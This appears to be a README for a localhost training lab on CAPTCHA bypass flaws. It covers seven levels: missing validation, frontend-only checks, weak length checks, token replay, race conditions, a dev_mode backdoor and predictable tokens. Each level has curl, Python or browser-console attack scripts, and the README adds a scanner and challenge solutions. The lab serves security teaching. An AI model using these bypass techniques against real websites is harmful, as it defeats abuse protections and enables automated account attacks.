# 🔐 Advanced CAPTCHA Bypass Lab

<div align="center">

![Version](https://img.shields.io/badge/version-2.0-blue)
![Difficulty](https://img.shields.io/badge/difficulty-Beginner%20to%20Advanced-green)
![Vulnerabilities](https://img.shields.io/badge/vulnerabilities-7-red)
![License](https://img.shields.io/badge/license-MIT-orange)

**A hands-on security research lab for learning CAPTCHA vulnerabilities in a safe, controlled environment.**

[Setup](#️-setup) • [Level 1](#-level-1-no-validation) • [Level 2](#-level-2-frontend-only) • [Level 3](#-level-3-weak-validation) • [Level 4](#-level-4-token-reuse) • [Level 5](#-level-5-race-condition) • [Level 6](#-level-6-api-bypass) • [Level 7](#-level-7-token-prediction) • [Challenges](#-challenge-mode)

</div>

---

## 📋 Table of Contents

- [Setup Instructions](#️-setup)
- [Level 1: No Validation](#-level-1-no-validation)
- [Level 2: Frontend Only](#-level-2-frontend-only)
- [Level 3: Weak Validation](#-level-3-weak-validation)
- [Level 4: Token Reuse](#-level-4-token-reuse)
- [Level 5: Race Condition](#-level-5-race-condition)
- [Level 6: API Bypass](#-level-6-api-bypass)
- [Level 7: Token Prediction](#-level-7-token-prediction)
- [Challenge Mode](#-challenge-mode)
- [Advanced Techniques](#-advanced-techniques)
- [Solution Summary](#-solution-summary)
- [Learning Checklist](#-learning-checklist)

---

## ⚙️ Setup

### Prerequisites

```bash
# Ubuntu/Debian
sudo apt update && sudo apt install nodejs npm

# macOS
brew install node

# Windows — download from https://nodejs.org
```

### Installation

```bash
# 1. Create and enter project directory
mkdir captcha-bypass-lab && cd captcha-bypass-lab

# 2. Copy app.js into this directory

# 3. Install dependencies
npm init -y
npm install express express-session axios

# 4. Start the lab
node app.js

# 5. Open http://localhost:3000 in your browser
```

### Verify Setup

```bash
curl http://localhost:3000
# Expected: HTML page response
```

---

## 🎯 Level 1: No Validation

**Endpoint:** `POST /api/vuln/1`

The server performs **no CAPTCHA validation whatsoever**. Any request succeeds regardless of token presence.

<details>
<summary><strong>Method 1 — Browser</strong></summary>

1. Open `http://localhost:3000/vuln/1`
2. Do **not** check the CAPTCHA box
3. Click "Test Vulnerability"
4. Observe success response

</details>

<details>
<summary><strong>Method 2 — curl</strong></summary>

```bash
curl -X POST http://localhost:3000/api/vuln/1 \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "username=admin&password=123"
```

</details>

<details>
<summary><strong>Method 3 — Python</strong></summary>

```python
import requests

response = requests.post("http://localhost:3000/api/vuln/1", data={
    "username": "admin",
    "password": "123"
})
print(response.json())
```

</details>

**Expected Response:**
```json
{
  "success": true,
  "message": "Login successful - NO CAPTCHA VALIDATION!",
  "vulnerability": "missing_validation"
}
```

✅ **Level 1 Complete**

---

## 🎯 Level 2: Frontend Only

**Endpoint:** `POST /api/vuln/2`

CAPTCHA is enforced only in browser JavaScript. The server merely checks whether the token field is **present** — not whether it is valid.

<details>
<summary><strong>Method 1 — Browser DevTools</strong></summary>

```javascript
// Open DevTools console (F12) and run:
document.querySelector('#g-recaptcha-response').value = 'fake_token_123';
// Then submit the form
```

</details>

<details>
<summary><strong>Method 2 — curl</strong></summary>

```bash
curl -X POST http://localhost:3000/api/vuln/2 \
  -d "username=admin&password=123&g-recaptcha-response=anything_works"
```

</details>

<details>
<summary><strong>Method 3 — Python</strong></summary>

```python
import requests

response = requests.post("http://localhost:3000/api/vuln/2", data={
    "username": "admin",
    "password": "123",
    "g-recaptcha-response": "fake_token_123"
})
print(response.json())
```

</details>

**Expected Response:**
```json
{
  "success": true,
  "message": "Login successful - Frontend validation only!",
  "vulnerability": "frontend_only"
}
```

✅ **Level 2 Complete**

---

## 🎯 Level 3: Weak Validation

**Endpoint:** `POST /api/vuln/3`

The server checks that a token exists and has a minimum length (>5 characters). No cryptographic verification occurs.

<details>
<summary><strong>Method 1 — Find the Minimum Length</strong></summary>

```python
import requests

url = "http://localhost:3000/api/vuln/3"

for length in range(1, 10):
    token = "a" * length
    r = requests.post(url, data={
        "username": "admin",
        "password": "123",
        "g-recaptcha-response": token
    })
    print(f"Length {length}: {r.status_code}")
```

</details>

<details>
<summary><strong>Method 2 — Direct Bypass</strong></summary>

```bash
# Any string longer than 5 characters works
curl -X POST http://localhost:3000/api/vuln/3 \
  -d "username=admin&password=123&g-recaptcha-response=bypass123"
```

</details>

**Expected Response:**
```json
{
  "success": true,
  "message": "Login successful - Weak validation!",
  "vulnerability": "weak_validation"
}
```

✅ **Level 3 Complete**

---

## 🎯 Level 4: Token Reuse

**Endpoint:** `POST /api/vuln/4`

Valid tokens are **never invalidated** after use, enabling replay attacks.

<details>
<summary><strong>Method 1 — Manual Capture via Browser</strong></summary>

1. Open `http://localhost:3000/vuln/4`
2. Solve the CAPTCHA once
3. Open DevTools → Network tab
4. Find the POST request and copy `g-recaptcha-response`
5. Replay that token as many times as needed

</details>

<details>
<summary><strong>Method 2 — Python Replay Attack</strong></summary>

```python
import requests

url = "http://localhost:3000/api/vuln/4"
valid_token = "03AGdBq27s_..."  # Token captured from browser

for attempt in range(1, 6):
    r = requests.post(url, data={
        "username": "admin",
        "password": "123",
        "g-recaptcha-response": valid_token
    })
    print(f"Attempt {attempt}: {r.json()}")
```

</details>

<details>
<summary><strong>Method 3 — Burp Suite Repeater</strong></summary>

1. Capture a valid request containing the token
2. Send to Repeater (`Ctrl+R`)
3. Click **Send** multiple times
4. Observe all requests succeed

</details>

**Expected Response:**
```json
{
  "success": true,
  "message": "Login successful - Token can be reused!",
  "vulnerability": "token_reuse"
}
```

✅ **Level 4 Complete**

---

## 🎯 Level 5: Race Condition

**Endpoint:** `POST /api/vuln/5`

No request locking allows multiple simultaneous requests to succeed with the same token.

<details>
<summary><strong>Method 1 — Python Threading</strong></summary>

```python
import requests
from concurrent.futures import ThreadPoolExecutor

url = "http://localhost:3000/api/vuln/5"
token = "race_test_token"

def send_request(i):
    r = requests.post(url, data={
        "username": "admin",
        "password": "123",
        "g-recaptcha-response": token
    }, timeout=5)
    print(f"[{i}] {r.status_code}: {r.json()}")

with ThreadPoolExecutor(max_workers=20) as executor:
    executor.map(send_request, range(20))
```

</details>

<details>
<summary><strong>Method 2 — Async JavaScript (Browser Console)</strong></summary>

```javascript
async function raceAttack() {
    const url = 'http://localhost:3000/api/vuln/5';
    const requests = Array.from({ length: 20 }, () =>
        fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
            body: 'username=admin&password=123&g-recaptcha-response=attack_token'
        }).then(r => r.json())
    );
    const results = await Promise.all(requests);
    const successes = results.filter(r => r.success).length;
    console.log(`Success rate: ${successes}/20`);
}
raceAttack();
```

</details>

**Expected Response:**
```json
{
  "success": true,
  "message": "Login successful - Race condition possible!",
  "vulnerability": "race_condition"
}
```

✅ **Level 5 Complete**

---

## 🎯 Level 6: API Bypass

**Endpoint:** `POST /api/vuln/6`

A development-mode backdoor skips all validation when `dev_mode=true` is present in the request.

<details>
<summary><strong>Method 1 — curl</strong></summary>

```bash
curl -X POST http://localhost:3000/api/vuln/6 \
  -d "username=admin&password=123&dev_mode=true"
```

</details>

<details>
<summary><strong>Method 2 — Enumerate Variations</strong></summary>

```python
import requests

url = "http://localhost:3000/api/vuln/6"
base = {"username": "admin", "password": "123"}

variations = [
    {"dev_mode": "true"},
    {"dev_mode": "1"},
    {"debug": "true"},
    {"env": "development"},
]

for v in variations:
    r = requests.post(url, data={**base, **v})
    print(f"{v} → {r.status_code}")
    if r.status_code == 200:
        print(f"  ✓ {r.json()}")
```

</details>

<details>
<summary><strong>Method 3 — JSON Payload</strong></summary>

```bash
curl -X POST http://localhost:3000/api/vuln/6 \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"123","dev_mode":true}'
```

</details>

**Expected Response:**
```json
{
  "success": true,
  "message": "Login successful - DEV MODE BYPASS!",
  "vulnerability": "dev_mode_backdoor"
}
```

✅ **Level 6 Complete**

---

## 🎯 Level 7: Token Prediction

**Endpoint:** `POST /api/vuln/7`

Tokens follow a predictable sequential pattern (`token_1`, `token_2`, `token_3`, ...), making them trivially guessable.

<details>
<summary><strong>Method 1 — Pattern Analysis</strong></summary>

```python
import requests

url = "http://localhost:3000/api/vuln/7"

for i in range(5):
    r = requests.post(url, data={"g-recaptcha-response": f"probe_{i}"})
    print(f"Probe {i}: {r.json()}")
    # Look for 'expected_format' hints in the response
```

</details>

<details>
<summary><strong>Method 2 — Sequential Brute Force</strong></summary>

```python
import requests, time

url = "http://localhost:3000/api/vuln/7"

for i in range(1, 30):
    token = f"token_{i}"
    r = requests.post(url, data={
        "username": "admin",
        "password": "123",
        "g-recaptcha-response": token
    })
    if r.status_code == 200:
        print(f"✓ Working token: {token}")
        print(f"  {r.json()}")
    time.sleep(0.3)
```

</details>

**Expected Response:**
```json
{
  "success": true,
  "message": "Login successful - Token can be predicted!",
  "vulnerability": "token_prediction",
  "expected_format": "token_X (where X increments)"
}
```

✅ **Level 7 Complete**

---

## 🏆 Challenge Mode

### Challenge 1 — Basic Bypass
**Goal:** Bypass CAPTCHA on endpoint 1 without any token.

```python
import requests
r = requests.post("http://localhost:3000/api/vuln/1", data={"username": "admin", "password": "123"})
print("✓ Done!" if r.status_code == 200 else "✗ Failed")
```

---

### Challenge 2 — Token Reuse × 3
**Goal:** Reuse the same token 3 times on endpoint 4.

Capture a token via browser DevTools, then:
```python
import requests

url = "http://localhost:3000/api/vuln/4"
token = "<YOUR_CAPTURED_TOKEN>"

successes = sum(
    1 for _ in range(3)
    if requests.post(url, data={"username": "admin", "password": "123", "g-recaptcha-response": token}).status_code == 200
)
print(f"✓ {successes}/3 succeeded" if successes == 3 else f"✗ Only {successes}/3")
```

---

### Challenge 3 — Race Condition (5 Parallel Requests)
**Goal:** Send 5 parallel requests with the same token to endpoint 5.

```python
from concurrent.futures import ThreadPoolExecutor
import requests

url = "http://localhost:3000/api/vuln/5"
results = []

def attack(i):
    r = requests.post(url, data={"username": "admin", "password": "123", "g-recaptcha-response": "rc_token"})
    results.append(r.status_code == 200)

with ThreadPoolExecutor(max_workers=5) as ex:
    ex.map(attack, range(5))

print(f"✓ {sum(results)}/5 succeeded")
```

---

### Challenge 4 — Token Prediction
**Goal:** Predict the next valid token on endpoint 7.

```python
import requests, time

url = "http://localhost:3000/api/vuln/7"
requests.post(url, data={"g-recaptcha-response": "init"})

for i in range(1, 15):
    r = requests.post(url, data={"username": "admin", "password": "123", "g-recaptcha-response": f"token_{i}"})
    if r.status_code == 200:
        print(f"✓ Predicted token: token_{i}")
        break
    time.sleep(0.5)
```

---

### Challenge 5 — Full Chain Exploit
**Goal:** Chain all 7 vulnerabilities in a single script.

See the [full chain exploit script](challenge5_solution.py) for a complete implementation that chains all vulnerabilities sequentially.

---

## 🚀 Advanced Techniques

### Automated Scanner

A complete scanner that probes all 7 endpoints and generates a vulnerability report:

```python
import requests, threading
from concurrent.futures import ThreadPoolExecutor

class CaptchaScanner:
    def __init__(self, target):
        self.target = target

    def test_endpoint(self, ep):
        url = f"{self.target}/api/vuln/{ep}"
        results = {}

        # No token
        r1 = requests.post(url, data={"username": "admin", "password": "123"}, timeout=5)
        results['no_token'] = r1.status_code

        # Fake token
        r2 = requests.post(url, data={
            "username": "admin", "password": "123",
            "g-recaptcha-response": "test_token_123"
        }, timeout=5)
        results['with_token'] = r2.status_code
        if r2.ok:
            results['response'] = r2.json()

        return results

    def scan_all(self):
        names = {1:"No Validation",2:"Frontend Only",3:"Weak Validation",
                 4:"Token Reuse",5:"Race Condition",6:"API Bypass",7:"Token Prediction"}
        for ep, name in names.items():
            result = self.test_endpoint(ep)
            status = "VULNERABLE" if result.get('with_token') == 200 else "SAFE"
            print(f"[{status}] Endpoint {ep} ({name}): {result}")

CaptchaScanner("http://localhost:3000").scan_all()
```

### Docker Compose Setup

```yaml
version: '3.8'
services:
  captcha-lab:
    build: .
    ports:
      - "3000:3000"
    environment:
      - NODE_ENV=development
    volumes:
      - ./app.js:/app/app.js
    restart: unless-stopped
```

---

## 📊 Solution Summary

| Level | Vulnerability     | Bypass Method           | Success Rate | Est. Time |
|-------|-------------------|-------------------------|:------------:|:---------:|
| 1     | No Validation     | Submit empty form       | 100%         | 1 min     |
| 2     | Frontend Only     | Send any fake token     | 100%         | 2 mins    |
| 3     | Weak Validation   | 6+ character string     | 100%         | 3 mins    |
| 4     | Token Reuse       | Replay captured token   | 100%         | 5 mins    |
| 5     | Race Condition    | Parallel requests       | 80–100%      | 10 mins   |
| 6     | API Bypass        | `dev_mode=true`         | 100%         | 2 mins    |
| 7     | Token Prediction  | Sequential guessing     | 90–100%      | 8 mins    |

---

## 🎓 Learning Checklist

- [ ] Understand CAPTCHA fundamentals
- [ ] Complete Level 1 — No Validation
- [ ] Complete Level 2 — Frontend Only
- [ ] Complete Level 3 — Weak Validation
- [ ] Complete Level 4 — Token Reuse
- [ ] Complete Level 5 — Race Condition
- [ ] Complete Level 6 — API Bypass
- [ ] Complete Level 7 — Token Prediction
- [ ] Complete Challenge 1
- [ ] Complete Challenge 2
- [ ] Complete Challenge 3
- [ ] Complete Challenge 4
- [ ] Complete Challenge 5 (Full Chain)
- [ ] Write a security findings report

---

## ⚠️ Legal & Ethical Notice

> This lab is for **educational purposes only** in controlled environments.

- ❌ Never test these techniques on real websites without explicit written permission
- ✅ Always practice responsible disclosure
- ✅ Use this knowledge to **build more secure systems**
- ✅ Share findings ethically

---

<div align="center">

🏁 **Congratulations on completing the CAPTCHA Bypass Lab!**

You now understand how CAPTCHA vulnerabilities arise, how to identify them safely, and how to remediate them in production systems.

*Use this knowledge responsibly.*

[Back to Top](#-advanced-captcha-bypass-lab)

</div>
